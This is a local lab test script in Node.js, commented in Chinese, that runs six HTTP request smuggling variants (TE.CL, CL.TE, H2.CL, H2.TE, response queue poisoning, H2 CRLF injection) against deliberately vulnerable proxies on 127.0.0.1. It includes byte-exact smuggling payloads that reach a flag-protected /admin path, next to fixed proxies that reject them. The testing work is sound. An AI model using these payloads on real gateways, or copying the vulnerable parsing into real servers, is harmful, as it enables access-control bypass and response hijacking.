// TE 变体六连测：TE.CL 十字节 / CL.TE chunk 扩展 / H2.CL 伪头 / H2.TE 降级保留 TE /
// 响应队列投毒（连接复用 + 响应按序错配）/ H2 头值裸 CRLF 降级注入
// 用法：node projects/web/lab08-tecl/run-variants.mjs
// 全部只监听 127.0.0.1 临时端口，不联网。
// V1/V2 用本文件内的 Node 靶场；V3–V6 转到 h2cl_lab.py / h2te_lab.py /
// queue_poison.py / h2crlf_lab.py（Node 内置 http2 会校验 content-length 且按 RFC
// 拒绝 TE 头、拒绝头值里的 CR/LF，无法建模易受攻击网关；V5 需要连接级响应队列，
// 用 Python 更直观）。
import net from 'node:net';
import { spawnSync } from 'node:child_process';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));

const FLAG = 'FLAG{tecl_smuggled}';

// ---------- 通用 HTTP/1.1 头部解析 ----------
function parseHead(buf) {
  const end = buf.indexOf('\r\n\r\n');
  if (end < 0) return null;
  const head = buf.subarray(0, end).toString('latin1');
  const lines = head.split('\r\n');
  const [method, path] = lines[0].split(' ');
  const headers = {};
  for (const line of lines.slice(1)) {
    const i = line.indexOf(':');
    if (i > 0) headers[line.slice(0, i).toLowerCase()] = line.slice(i + 1).trim();
  }
  return { end, method, path, headers };
}

// chunked 体边界；allowExt=false 时模拟「只认 0\r\n，不认 chunk-ext」的旧解析器
function chunkedEnd(buf, start, allowExt) {
  let p = start;
  for (;;) {
    const lineEnd = buf.indexOf('\r\n', p);
    if (lineEnd < 0) return null;
    const line = buf.subarray(p, lineEnd).toString('latin1');
    const semi = line.indexOf(';');
    if (semi >= 0 && !allowExt) return { error: 'chunk-ext-not-accepted' };
    const sizeStr = (semi >= 0 ? line.slice(0, semi) : line).trim();
    if (!/^[0-9a-fA-F]+$/.test(sizeStr)) return { error: 'bad-chunk-size' };
    const size = parseInt(sizeStr, 16);
    p = lineEnd + 2;
    if (size === 0) {
      if (buf.length < p + 2) return null;
      if (buf.subarray(p, p + 2).toString('latin1') === '\r\n') return { end: p + 2 };
      const trailerEnd = buf.indexOf('\r\n\r\n', p);
      if (trailerEnd < 0) return null;
      return { end: trailerEnd + 4 };
    }
    p += size;
    if (buf.length < p + 2) return null;
    if (buf.subarray(p, p + 2).toString('latin1') !== '\r\n') return { error: 'bad-chunk-crlf' };
    p += 2;
  }
}

// ---------- 后端：priority=cl 先看 Content-Length，priority=te 先看 Transfer-Encoding ----------
function createBackend({ priority, allowExt = true }) {
  return net.createServer((sock) => {
    let buf = Buffer.alloc(0);
    const respond = (status, body) => {
      sock.write(`HTTP/1.1 ${status}\r\nContent-Length: ${Buffer.byteLength(body)}\r\n\r\n${body}`);
    };
    sock.on('data', (d) => {
      buf = Buffer.concat([buf, d]);
      for (;;) {
        const h = parseHead(buf);
        if (!h) return;
        if (!h.method || !h.path || h.path[0] !== '/') { sock.end(); return; }
        const te = (h.headers['transfer-encoding'] || '').toLowerCase();
        const clRaw = h.headers['content-length'];
        let bodyEnd;
        if (priority === 'cl' && clRaw !== undefined) {
          bodyEnd = h.end + 4 + parseInt(clRaw, 10);
          if (buf.length < bodyEnd) return;
        } else if (te.includes('chunked')) {
          const r = chunkedEnd(buf, h.end + 4, allowExt);
          if (!r) return;
          if (r.error) { respond('400 Bad Request', r.error); sock.end(); return; }
          bodyEnd = r.end;
        } else {
          bodyEnd = h.end + 4;
        }
        const internal = h.headers['x-internal'] === '1';
        if (h.path === '/admin' && internal) respond('200 OK', FLAG);
        else if (h.path === '/') respond('200 OK', 'OK');
        else respond('404 Not Found', 'not found');
        buf = buf.subarray(bodyEnd);
      }
    });
    sock.on('error', () => {});
  });
}

// ---------- 前端 A：按 TE 解析（TE.CL 的 TE 侧） ----------
function createProxyTE(backendPort, { vulnerable }) {
  return net.createServer((client) => {
    let buf = Buffer.alloc(0);
    let up = null;
    const upstream = () => {
      if (up) return up;
      up = net.connect(backendPort, '127.0.0.1');
      up.on('data', (r) => client.write(r));
      up.on('end', () => client.end());
      up.on('error', () => client.end());
      return up;
    };
    client.on('data', (d) => {
      buf = Buffer.concat([buf, d]);
      const h = parseHead(buf);
      if (!h) return;
      const te = (h.headers['transfer-encoding'] || '').toLowerCase();
      const hasCL = h.headers['content-length'] !== undefined;
      if (hasCL && te.includes('chunked') && !vulnerable) {
        client.end('HTTP/1.1 400 Bad Request\r\nContent-Length: 0\r\n\r\n');
        return;
      }
      let bodyEnd;
      if (te.includes('chunked')) {
        const r = chunkedEnd(buf, h.end + 4, true);
        if (!r) return;
        if (r.error) { client.end('HTTP/1.1 400 Bad Request\r\nContent-Length: 0\r\n\r\n'); return; }
        bodyEnd = r.end;
      } else {
        bodyEnd = h.end + 4 + parseInt(h.headers['content-length'] || '0', 10);
        if (buf.length < bodyEnd) return;
      }
      const out = buf.subarray(0, bodyEnd);
      buf = buf.subarray(bodyEnd);
      upstream().write(out);
    });
    client.on('error', () => {});
    client.on('close', () => { if (up) up.end(); });
  });
}

// ---------- 前端 B：按 CL 解析（CL.TE 的 CL 侧） ----------
function createProxyCL(backendPort, { vulnerable }) {
  return net.createServer((client) => {
    let buf = Buffer.alloc(0);
    let up = null;
    const upstream = () => {
      if (up) return up;
      up = net.connect(backendPort, '127.0.0.1');
      up.on('data', (r) => client.write(r));
      up.on('end', () => client.end());
      up.on('error', () => client.end());
      return up;
    };
    client.on('data', (d) => {
      buf = Buffer.concat([buf, d]);
      const h = parseHead(buf);
      if (!h) return;
      const te = (h.headers['transfer-encoding'] || '').toLowerCase();
      const hasCL = h.headers['content-length'] !== undefined;
      if (hasCL && te.includes('chunked') && !vulnerable) {
        client.end('HTTP/1.1 400 Bad Request\r\nContent-Length: 0\r\n\r\n');
        return;
      }
      const bodyEnd = h.end + 4 + parseInt(h.headers['content-length'] || '0', 10);
      if (buf.length < bodyEnd) return;
      const out = buf.subarray(0, bodyEnd);
      buf = buf.subarray(bodyEnd);
      upstream().write(out);
    });
    client.on('error', () => {});
    client.on('close', () => { if (up) up.end(); });
  });
}

// ---------- 工具 ----------
const listen = (s) => new Promise((res) => s.listen(0, '127.0.0.1', () => res(s.address().port)));

function exchange(port, payload, waitMs = 400) {
  return new Promise((resolve) => {
    let out = '';
    const s = net.connect(port, '127.0.0.1', () => s.write(payload));
    s.on('data', (d) => (out += d.toString('latin1')));
    s.on('error', () => {});
    setTimeout(() => { try { s.end(); } catch {} resolve(out); }, waitMs);
  });
}

let failed = 0;
let total = 0;
const check = (name, ok, detail) => {
  total++;
  console.log(`${ok ? 'PASS' : 'FAIL'} ${name}${detail ? ' :: ' + detail : ''}`);
  if (!ok) failed++;
};
const hasFlag = (s) => s.includes(FLAG);
const firstLine = (s) => (s.split('\r\n')[0] || '(empty)');

// ---------- V1：TE.CL 十字节（CL=10 恰好覆盖 10 字节块头） ----------
// 块头 "30;pad=x\r\n" = 10 字节；块数据 48 字节（完整 /admin 请求）；
// 前端按 TE 收完整 chunked 体转发，后端按 CL 只吃 10 字节，剩余 48 字节被当成下一个请求。
{
  const data = 'GET /admin HTTP/1.1\r\nX-Internal: 1\r\nX-P: 123\r\n\r\n';
  if (data.length !== 48) throw new Error('V1 chunk data must be 48 bytes, got ' + data.length);
  const chunkHead = '30;pad=x\r\n';
  if (chunkHead.length !== 10) throw new Error('V1 chunk head must be 10 bytes');
  const payload =
    'POST / HTTP/1.1\r\nHost: victim\r\nContent-Length: 10\r\nTransfer-Encoding: chunked\r\n\r\n' +
    chunkHead + data + '\r\n0\r\n\r\n';

  const backend = createBackend({ priority: 'cl' });
  const bp = await listen(backend);
  const vuln = createProxyTE(bp, { vulnerable: true });
  const vp = await listen(vuln);
  const safe = createProxyTE(bp, { vulnerable: false });
  const sp = await listen(safe);
  try {
    const control = await exchange(vp, 'GET /admin HTTP/1.1\r\nHost: victim\r\n\r\n');
    check('v1-control: 直接 GET /admin 无内部头被拒', !hasFlag(control) && /404/.test(control), firstLine(control));
    const attack = await exchange(vp, payload);
    check('v1-exploit: TE.CL 十字节走私命中 /admin', hasFlag(attack), firstLine(attack));
    const fixed = await exchange(sp, payload);
    check('v1-fixed: CL+TE 并存被 400 拒绝', /400/.test(fixed) && !hasFlag(fixed), firstLine(fixed));
  } finally { vuln.close(); safe.close(); backend.close(); }
}

// ---------- V2：CL.TE + 终止块 chunk 扩展 ----------
// 前端按 CL=54 原样转发；后端按 TE 在 "0;pad=ABCDEF\r\n\r\n"（16 字节）收尾，
// 剩下 38 字节（完整 /admin 请求）落进后端连接缓冲区。
{
  const term = '0;pad=ABCDEF\r\n\r\n';
  const smuggled = 'GET /admin HTTP/1.1\r\nX-Internal: 1\r\n\r\n';
  if (term.length !== 16 || smuggled.length !== 38) throw new Error('V2 byte accounting broken');
  const cl = term.length + smuggled.length; // 54
  const payload =
    `POST / HTTP/1.1\r\nHost: victim\r\nContent-Length: ${cl}\r\nTransfer-Encoding: chunked\r\n\r\n` +
    term + smuggled;

  const be = createBackend({ priority: 'te', allowExt: true });
  const bp = await listen(be);
  const vuln = createProxyCL(bp, { vulnerable: true });
  const vp = await listen(vuln);
  const safe = createProxyCL(bp, { vulnerable: false });
  const sp = await listen(safe);
  // 对照：不认 chunk-ext 的旧后端
  const strict = createBackend({ priority: 'te', allowExt: false });
  const stp = await listen(strict);
  const strictProxy = createProxyCL(stp, { vulnerable: true });
  const stpp = await listen(strictProxy);
  try {
    const control = await exchange(vp, 'GET /admin HTTP/1.1\r\nHost: victim\r\n\r\n');
    check('v2-control: 直接 GET /admin 无内部头被拒', !hasFlag(control) && /404/.test(control), firstLine(control));
    const attack = await exchange(vp, payload);
    check('v2-exploit: CL.TE + chunk 扩展走私命中 /admin', hasFlag(attack), firstLine(attack));
    const fixed = await exchange(sp, payload);
    check('v2-fixed: CL+TE 并存被 400 拒绝', /400/.test(fixed) && !hasFlag(fixed), firstLine(fixed));
    const strictOut = await exchange(stpp, payload);
    check('v2-control-strict: 只认 0\\r\\n 的后端 400，不产生走私', !hasFlag(strictOut) && /400/.test(strictOut), firstLine(strictOut));
  } finally { vuln.close(); safe.close(); be.close(); strict.close(); strictProxy.close(); }
}

// ---------- V3：H2.CL 伪头（content-length: 0 + DATA 里塞整条请求） ----------
// Node 内置 http2（nghttp2）会校验 CL 与 DATA 长度一致，无法建模「网关照抄 CL、
// 再拼 DATA」的缺口；因此 V3 在 h2cl_lab.py 里用 hyper-h2 协议状态机跑，
// 本文件只负责调用并把它那 3 条断言并入总计。
{
  const py = spawnSync('python', [path.join(HERE, 'h2cl_lab.py')], {
    encoding: 'utf8',
    env: { ...process.env, PYTHONIOENCODING: 'utf-8' },
    timeout: 30000,
  });
  const lines = ((py.stdout || '') + (py.stderr || ''))
    .split(/\r?\n/)
    .filter((l) => /^(PASS|FAIL) /.test(l));
  if (lines.length === 0) {
    check('v3-h2cl: Python 靶场无输出（python 不在 PATH？）', false, (py.error && py.error.code) || 'no PASS/FAIL lines');
  } else {
    for (const line of lines) check(line.slice(5), line.startsWith('PASS '));
  }
}

// ---------- V4：H2.TE 降级保留 transfer-encoding ----------
// 前端终止 h2 后把普通头（含 transfer-encoding: chunked）照抄进 H1.1，
// DATA 原样拼接：0\r\n\r\n 让后端提前结束请求体，后面 38 字节成为下一条请求。
// hyper-h2 按 RFC 9113 拒绝/剥离 TE 头，h2te_lab.py 里做了最小 patch。
{
  const py = spawnSync('python', [path.join(HERE, 'h2te_lab.py')], {
    encoding: 'utf8',
    env: { ...process.env, PYTHONIOENCODING: 'utf-8' },
    timeout: 30000,
  });
  const lines = ((py.stdout || '') + (py.stderr || ''))
    .split(/\r?\n/)
    .filter((l) => /^(PASS|FAIL) /.test(l));
  if (lines.length === 0) {
    check('v4-h2te: Python 靶场无输出（python 不在 PATH？）', false, (py.error && py.error.code) || 'no PASS/FAIL lines');
  } else {
    for (const line of lines) check(line.slice(5), line.startsWith('PASS '));
  }
}

// ---------- V5：响应队列投毒（response queue poisoning） ----------
// 前端把 A/B 的请求复用到同一条后端连接、一请求一响应按序回包；A#1 的
// Content-Length=10 让后端只吃 chunk 头，余下 48 字节成为下一条请求。
// 后端响应队列因此多一条 A 的走私响应：B 收到它（FLAG），A#2 收到 B 的真实响应。
// fixed：前端每请求新开上游连接，读完一条响应即关，走私尾巴随连接丢弃。
{
  const py = spawnSync('python', [path.join(HERE, 'queue_poison.py')], {
    encoding: 'utf8',
    env: { ...process.env, PYTHONIOENCODING: 'utf-8' },
    timeout: 30000,
  });
  const lines = ((py.stdout || '') + (py.stderr || ''))
    .split(/\r?\n/)
    .filter((l) => /^(PASS|FAIL) /.test(l));
  if (lines.length === 0) {
    check('v5-queue: Python 靶场无输出（python 不在 PATH？）', false, (py.error && py.error.code) || 'no PASS/FAIL lines');
  } else {
    for (const line of lines) check(line.slice(5), line.startsWith('PASS '));
  }
}

// ---------- V6：H2 头值裸 CRLF 降级注入 ----------
// HTTP/2 头值里夹带裸 \r\n（RFC 9113 字段校验禁止），网关降级 H1.1 时原样拼接：
// 一个头值先结束当前请求，再拆出一条完整的 GET /admin。hyper-h2 4.4.1 的收包侧
// 会拒绝头值里的 CR/LF，h2crlf_lab.py 里只放开这一个口子（头名/NUL/首尾空白仍校验）。
{
  const py = spawnSync('python', [path.join(HERE, 'h2crlf_lab.py')], {
    encoding: 'utf8',
    env: { ...process.env, PYTHONIOENCODING: 'utf-8' },
    timeout: 30000,
  });
  const lines = ((py.stdout || '') + (py.stderr || ''))
    .split(/\r?\n/)
    .filter((l) => /^(PASS|FAIL) /.test(l));
  if (lines.length === 0) {
    check('v6-h2crlf: Python 靶场无输出（python 不在 PATH？）', false, (py.error && py.error.code) || 'no PASS/FAIL lines');
  } else {
    for (const line of lines) check(line.slice(5), line.startsWith('PASS '));
  }
}

console.log(failed === 0
  ? `WEB_TE_VARIANTS: PASS (${total} 断言，全绿)`
  : `WEB_TE_VARIANTS: FAIL (${failed} 条失败)`);
process.exit(failed === 0 ? 0 : 1);
